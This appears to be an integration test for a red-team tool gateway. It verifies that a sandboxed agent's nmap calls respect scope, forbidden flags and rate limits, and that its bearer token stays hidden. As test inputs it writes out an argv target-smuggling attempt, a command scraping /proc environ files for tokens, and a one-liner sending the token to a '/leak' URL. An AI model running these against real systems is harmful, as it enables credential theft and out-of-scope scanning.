#!/usr/bin/env python3
"""Stage 7 end-to-end check (runs in the spike VM, lab up, Control Plane venv at ~/cp/.venv).

An agent sandbox calls tools through the Tool Gateway listening on the VM host address. The agent's
gateway token is stored as an OpenShell provider credential, so the sandbox only sees a placeholder
and the proxy injects the token only on requests to the gateway endpoint.

Usage: ~/cp/.venv/bin/python tests/integration/tool_gateway_openshell.py [--out FILE]
"""
import argparse
import base64
import json
import subprocess
import sys
import tempfile
import time
from datetime import datetime, timedelta, timezone
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT))
from redline.db import connect  # noqa: E402
from redline.enforcement import OpenShellEnforcer  # noqa: E402
from redline.store import Store  # noqa: E402
from redline.toolgw import ToolGateway  # noqa: E402

HOST, PORT = "10.0.2.15", 8701
IN, OUT = "198.51.100.20", "203.0.113.50"
PROFILE = f"""id: redline-toolgw
display_name: Redline Tool Gateway
description: Agent token for the Redline Tool Gateway
category: data
inference_capable: false
credentials:
  - name: agent_token
    description: Tool Gateway agent token
    env_vars: [RL_TOOLGW_TOKEN]
    required: true
    auth_style: bearer
    header_name: authorization
discovery:
  credentials: [agent_token]
endpoints:
  - host: {HOST}
    port: {PORT}
    path: /v1/tool-calls/**
    protocol: rest
    enforcement: enforce
    access: read-write
binaries:
  - /usr/bin/python3.12
"""


def sh(args, timeout=120, **kw):
    p = subprocess.run(args, shell=isinstance(args, str), capture_output=True, text=True, timeout=timeout, **kw)
    return p.returncode, (p.stdout + p.stderr).strip()


def target_rows(name, since):
    _, out = sh(["sudo", "podman", "logs", name])
    rows = []
    for line in out.splitlines():
        try:
            r = json.loads(line)
        except ValueError:
            continue
        if r.get("ts", 0) >= since:
            rows.append(r)
    return rows


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--out")
    args = ap.parse_args()
    now = datetime.now(timezone.utc)
    db = str(Path(tempfile.mkdtemp()) / "cp.db")
    store = Store(connect(db))
    gw = ToolGateway(store)
    store.create_customer("acme", "ACME", "e2e")
    op = store.create_operation("acme", "tool-e2e", (now - timedelta(hours=1)).isoformat(),
                                (now + timedelta(days=1)).isoformat(), "e2e")
    store.activate_operation(op["id"], "e2e")
    agent = store.register_agent(op["id"], "recon-1", "recon", "e2e")
    gw.set_policy(op["id"], {"targets": [f"{IN}/32", "in.lab.test"],
                             "tools": {"nmap": {"forbidden_args": ["-sU", "--script"], "max_per_minute": 3,
                                                "requires_targets": True}}}, "e2e")
    token = gw.issue_token(agent["id"], "e2e")

    profile = Path(tempfile.mkdtemp()) / "redline-toolgw.yaml"
    profile.write_text(PROFILE)
    sh(["openshell", "provider", "delete", "cust-acme-toolgw-recon-1"])
    sh(["openshell", "profile", "delete", "--global", "redline-toolgw"])
    rc, out = sh(["openshell", "profile", "import", "-f", str(profile), "--global"])
    assert rc == 0, out
    provider = "cust-acme-toolgw-recon-1"
    sh(["openshell", "provider", "delete", provider])
    rc, out = sh(["openshell", "provider", "create", "--name", provider, "--type", "redline-toolgw",
                  "--credential", f"RL_TOOLGW_TOKEN={token}"])
    assert rc == 0, out

    server = subprocess.Popen([sys.executable, "-m", "redline", "--db", db, "serve-tools", "--host", HOST,
                               "--port", str(PORT)], cwd=ROOT, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(3)
    assert server.poll() is None, "Tool Gateway did not start (is port 8701 already in use?)"
    results = []
    try:
        enf = OpenShellEnforcer(store, image="localhost/spike-tools:1")
        sh(["openshell", "sandbox", "delete", agent["sandbox_name"]])
        # 9000 is the lab's TCP listener, which logs every connection (8080 logs HTTP requests only).
        scope = {"scope_acme": {"endpoints": [{"host": IN, "port": 9000, "enforcement": "enforce"}],
                                "binaries": [{"path": "/usr/bin/nmap"}]}}
        sb = enf.provision(agent["id"], "e2e", network_policies=scope, providers=[provider])
        for _ in range(60):
            if sh(["openshell", "sandbox", "exec", "-n", sb, "--no-tty", "--", "true"], 20)[0] == 0:
                break
            time.sleep(1)
        wrapper = base64.b64encode((ROOT / "redline/agent_tool.py").read_bytes()).decode()
        sh(["openshell", "sandbox", "exec", "-n", sb, "--no-tty", "--", "sh", "-c",
            f"echo {wrapper} | base64 -d > /sandbox/agent_tool.py"])

        def run(script):
            return sh(["openshell", "sandbox", "exec", "-n", sb, "--no-tty", "--", "sh", "-c",
                       f"export RL_TOOLGW_URL=http://{HOST}:{PORT}; {script}"], 90)

        def tool_events(since_seq):
            return [e for e in reversed(store.list_events()) if e["event_type"] == "tool.call"][since_seq:]

        def check(name, passed, **detail):
            results.append({"check": name, "passed": bool(passed), **detail})
            print(f"[{'PASS' if passed else 'FAIL'}] {name} {json.dumps(detail)[:200]}", flush=True)

        def scenario(name, cmd, expect_rc, target, expect_hits):
            before = len(tool_events(0))
            t0 = time.time()
            rc, out = run(cmd)
            time.sleep(1)
            hits = [r for r in target_rows(target, t0) if r["kind"] in ("tcp_connect", "http")]
            evs = tool_events(before)
            ok = (rc == expect_rc) and (bool(hits) == expect_hits)
            check(name, ok, rc=rc, target_hits=len(hits), tool_events=[(e["action"], e["decision"]) for e in evs],
                  reason=(evs[0]["reason"] if evs else None), output=out[-120:])
            return evs

        evs = scenario("allowed nmap through gateway executes and is logged",
                       f"python3 agent_tool.py nmap --target {IN} -- -sT -Pn -n -p 9000 {IN}", 0, "target-in", True)
        check("allowed call has decision and result events", [e["action"] for e in evs] == ["call nmap", "result"])
        scenario("RoE-forbidden flag denied before execution",
                 f"python3 agent_tool.py nmap --target {IN} -- -sU -Pn -n -p 9000 {IN}", 126, "target-in", False)
        scenario("out-of-scope target denied",
                 f"python3 agent_tool.py nmap --target {OUT} -- -sT -Pn -n -p 8080 {OUT}", 126, "target-out", False)
        scenario("out-of-scope destination smuggled in argv denied",
                 f"python3 agent_tool.py nmap --target {IN} -- -sT -Pn -n -p 9000 {IN} {OUT}", 126, "target-out", False)
        before = len(tool_events(0))
        t0 = time.time()
        rc, out = run(f"nmap -sT -Pn -n -p 8080 {OUT}")
        time.sleep(1)
        hits = [r for r in target_rows("target-out", t0) if r["kind"] in ("tcp_connect", "http")]
        _, logs = sh(["openshell", "logs", sb, "-n", "200"])
        check("tool run without the gateway: not logged as tool.call, still confined by the network layer",
              not hits and len(tool_events(before)) == 0 and f"{OUT}:8080" in logs and "DENIED" in logs,
              target_hits=len(hits))
        rc, out = run("env | grep RL_TOOLGW_TOKEN; cat /proc/*/environ 2>/dev/null | tr '\\0' '\\n' | grep -c 'rlat[_]'")
        check("sandbox holds only a placeholder for the agent token",
              "openshell:resolve" in out and out.strip().endswith("0") and token not in out, output=out[-120:])
        t0 = time.time()
        run(f"python3 -c \"import os,urllib.request as u; u.urlopen(u.Request('http://{IN}:8080/leak', "
            f"headers={{'Authorization': 'Bearer ' + os.environ['RL_TOOLGW_TOKEN']}}), timeout=5)\"")
        time.sleep(1)
        leaked = [r for r in target_rows("target-in", t0) if "rlat_" in (r.get("authorization") or "")]
        check("token is not injected for any other endpoint", not leaked, leaked=len(leaked))
        rcs = [run(f"python3 agent_tool.py nmap --target {IN} -- -sT -Pn -n -p 9000 {IN}")[0] for _ in range(3)]
        check("rate limit (3/min) denies further calls", rcs[-1] == 126, rcs=rcs)
    finally:
        server.terminate()
        sh(["openshell", "sandbox", "delete", agent["sandbox_name"]])
        sh(["openshell", "provider", "delete", provider])

    passed = all(r["passed"] for r in results)
    result = {"time": now.isoformat(), "checks": results, "passed": passed,
              "tool_call_events": len([e for e in store.list_events() if e["event_type"] == "tool.call"])}
    if args.out:
        Path(args.out).write_text(json.dumps(result, indent=2))
    print("passed" if passed else "FAILED")
    return 0 if passed else 1


if __name__ == "__main__":
    sys.exit(main())
